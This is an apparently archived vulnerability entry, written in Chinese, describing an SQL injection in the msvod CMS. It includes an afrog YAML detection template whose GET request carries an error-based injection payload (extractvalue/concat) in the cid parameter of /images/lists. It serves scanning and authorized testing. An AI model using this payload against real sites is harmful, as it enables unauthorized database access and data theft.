---
title: 'msvod-sqli: msvod sqli'
cve: ''
severity: 高危
type: ''
vendor: ''
product: msvod
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/msvod-sqli.yaml
biupoc_url: https://poc.biu.life/ti/tE7Aa02ULcWEamfgI4bhL24IahKLftXvd2rSpiwmBYtqDpIM9ARvqDw
references:
- https://www.exploit-db.com/exploits/45062
- https://www.cvedetails.com/cve/CVE-2018-14418/
- https://www.clouddefense.ai/cve/2018/CVE-2018-14418
- https://github.com/advisories/GHSA-29f6-fjcr-g3qx
- https://cve.imfht.com/detail/CVE-2019-11375?lang=en
---

# msvod-sqli: msvod sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tE7Aa02ULcWEamfgI4bhL24IahKLftXvd2rSpiwmBYtqDpIM9ARvqDw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：msvod
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

msvod 存在SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息

## PoC

```yaml
id: msvod-sqli

info:
  name: msvod sqli
  author: jinqi
  severity: high
  description: |-
    msvod 存在SQL注入漏洞，攻击者通过漏洞可以获取数据库敏感信息
  tags: msvod,sqli
  created: 2025/03/27

set:
  r1: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: GET
      path: /images/lists?cid=1 ) ORDER BY 1 desc,extractvalue(rand(),concat(0x7c,md5({{r1}}))) desc --+a
    expression: response.body.bcontains(bytes(substr(md5(string(r1)), 0, 31)))
expression: r0()
```

独立文件：[`pocs/2025/2025_msvod-sqli-msvod-sqli.yaml`](../../pocs/2025/2025_msvod-sqli-msvod-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/msvod-sqli.yaml
- https://www.exploit-db.com/exploits/45062
- https://www.cvedetails.com/cve/CVE-2018-14418/
- https://www.clouddefense.ai/cve/2018/CVE-2018-14418
- https://github.com/advisories/GHSA-29f6-fjcr-g3qx
- https://cve.imfht.com/detail/CVE-2019-11375?lang=en
